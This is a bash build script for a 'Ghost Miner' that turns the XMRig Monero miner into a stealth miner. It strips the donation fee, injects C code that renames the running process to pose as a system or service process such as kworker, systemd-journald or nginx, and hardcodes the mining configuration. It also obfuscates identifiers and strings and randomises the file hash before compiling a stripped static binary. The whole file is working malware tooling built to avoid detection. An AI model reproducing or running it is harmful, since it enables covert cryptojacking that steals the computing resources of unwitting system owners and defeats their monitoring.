#!/bin/bash
# [Location: Target Build Server, Date: $(date)]
# Ghost Miner Build Script - Automated Compilation & Obfuscation (Polymorphic)

set -e

# --- Configuration ---
REPO_URL="https://github.com/xmrig/xmrig.git"
BUILD_DIR="xmrig_build"
CONFIG_FILE="ghost_config.json"
POLY_MAP="poly_map.json"

# Check if config file exists
if [ ! -f "$CONFIG_FILE" ]; then
    echo "[!] Error: Configuration file $CONFIG_FILE not found. Run builder.py instead."
    exit 1
fi

# Read the minified JSON config
MINIFIED_CONFIG=$(cat "$CONFIG_FILE")

# --- Dependencies ---
echo "[*] Installing Dependencies..."
if [ "$(id -u)" -eq 0 ]; then
    apt-get update -qq
    apt-get install -yqq git build-essential cmake libuv1-dev libssl-dev libhwloc-dev python3 python3-pip
else
    echo "[!] Warning: Not running as root. Assuming dependencies are installed."
fi

# --- Clone Repository ---
echo "[*] Cloning XMRig Repository..."
if [ -d "$BUILD_DIR" ]; then
    rm -rf "$BUILD_DIR"
fi
git clone "$REPO_URL" "$BUILD_DIR"
cd "$BUILD_DIR"

# --- Patch 1: Remove Donation ---
echo "[*] Applying Patch: Remove Donation Fee..."
# Handle both old XMRig (DonateStrategy.cpp) and new XMRig (donate.h) locations
DONATE_PATCHED=0
for DONATE_FILE in src/net/strategies/DonateStrategy.cpp src/donate.h; do
    if [ -f "$DONATE_FILE" ]; then
        sed -i 's/kMinimumDonateLevel = 1/kMinimumDonateLevel = 0/g' "$DONATE_FILE"
        sed -i 's/kDefaultDonateLevel = 1/kDefaultDonateLevel = 0/g' "$DONATE_FILE"
        sed -i 's/kDefaultDonateLevel = 5/kDefaultDonateLevel = 0/g' "$DONATE_FILE"
        echo "[+] Patched donation in: $DONATE_FILE"
        DONATE_PATCHED=1
    fi
done
if [ "$DONATE_PATCHED" -eq 0 ]; then
    echo "[!] Warning: Could not find donation source file. Manual patching may be required."
fi

# --- Patch 2: Polymorphism (Process Masquerading) ---
echo "[*] Applying Patch: Process Masquerading (Polymorphism)..."
# We inject the code into src/App.cpp at the beginning of main()

cat <<EOF > injection.cpp
    // START OF GHOST MASQUERADE
    // Polymorphic Process Name Selection
    const char* ghost_names[] = {
        "/usr/bin/python3 -m ipykernel_launcher",
        "dockerd --containerd=/run/containerd/containerd.sock",
        "kworker/u16:0-events_unbound",
        "systemd-journald",
        "/usr/sbin/apache2 -k start",
        "/usr/sbin/mysqld --daemonize",
        "nginx: worker process",
        "gnome-shell --mode=user"
    };

    srand(time(0) + getpid());
    int name_idx = rand() % (sizeof(ghost_names) / sizeof(ghost_names[0]));
    const char* fake_name = ghost_names[name_idx];

    // Clear argv[0]
    if (argc > 0 && argv[0]) {
        memset(argv[0], 0, strlen(argv[0]));
        strncpy(argv[0], fake_name, strlen(fake_name));
    }
    // prctl is Linux specific, ensuring we include the header
    // prctl(PR_SET_NAME, "kworker", 0, 0, 0);
    // END OF GHOST MASQUERADE
EOF

# Inject headers
sed -i 's/#include "App.h"/#include "App.h"\n#include <string.h>\n#include <stdlib.h>\n#include <time.h>\n#include <unistd.h>/' src/App.cpp

# Inject the logic into main()
# Locate "int main(int argc, char **argv)" and append the injection code after the opening brace
sed -i '/int main(int argc, char \*\*argv)/!b;n;r injection.cpp' src/App.cpp
rm injection.cpp

echo "[+] Polymorphism patch applied."

# --- Patch 3: Hardcoded Configuration ---
echo "[*] Applying Patch: Hardcoded Configuration..."
ESCAPED_CONFIG=$(echo "$MINIFIED_CONFIG" | sed 's/\\/\\\\/g' | sed 's/\"/\\"/g')
CONFIG_VAR_NAME=$(grep -oE "constexpr const char \*k[a-zA-Z0-9]+ =" src/core/config/Config_default.h | awk '{print $4}')
if [ -z "$CONFIG_VAR_NAME" ]; then CONFIG_VAR_NAME="kDefaultConfig"; fi

# Assuming newer XMRig structure which uses R"(...)" for raw string
cat <<EOF > src/core/config/Config_default.h
#ifndef XMRIG_CONFIG_DEFAULT_H
#define XMRIG_CONFIG_DEFAULT_H

namespace xmrig {

constexpr const char *kDefaultJSON = R"($MINIFIED_CONFIG)";

} // namespace xmrig

#endif // XMRIG_CONFIG_DEFAULT_H
EOF
echo "[+] Configuration hardcoded."

# --- Patch 4: Advanced Polymorphism (Source Code Obfuscation) ---
echo "[*] Applying Advanced Polymorphism..."

if [ -f "../$POLY_MAP" ]; then
    # Use CSOA Transform Engine for Semantic-Aware Obfuscation & Encryption
    # Handles:
    # 1. Identifier Renaming (Context-Aware)
    # 2. String Literal Encryption (Runtime Decryption)
    # 3. Header Injection
    echo "[*] Launching CSOA Transform Engine (Phases 1 & 3)..."
    if [ -f "../csoa_transform.py" ]; then
        python3 ../csoa_transform.py "../$POLY_MAP" "src"
        echo "[+] Source code transformed: Identifiers Renamed + Strings Encrypted."
    else
        echo "[!] Error: csoa_transform.py not found!"
        exit 1
    fi
else
    echo "[!] Warning: poly_map.json not found. Skipping advanced polymorphism."
fi

# Insert Junk Code (NOPs)
# Simple approach: Append a random comment to src/App.cpp to change file hash
RANDOM_JUNK="// JUNK_CODE_$(head /dev/urandom | tr -dc A-Za-z0-9 | head -c 16)"
echo "$RANDOM_JUNK" >> src/App.cpp
echo "[+] Junk code inserted."


# --- Compilation ---
echo "[*] Starting Static Compilation..."
mkdir build
cd scripts
./build_deps.sh
cd ../build
cmake .. -DXMRIG_DEPS=scripts/deps -DBUILD_STATIC=ON -DCMAKE_BUILD_TYPE=Release
make -j$(nproc)

# --- Final Cleanup ---
echo "[*] Stripping Binary..."
strip -s xmrig

echo "[*] Build Complete."
mv xmrig ../../ghost_miner
cd ../..
echo "[+] Binary saved as: ghost_miner"
ls -lh ghost_miner

# Cleanup build directory
# rm -rf "$BUILD_DIR"
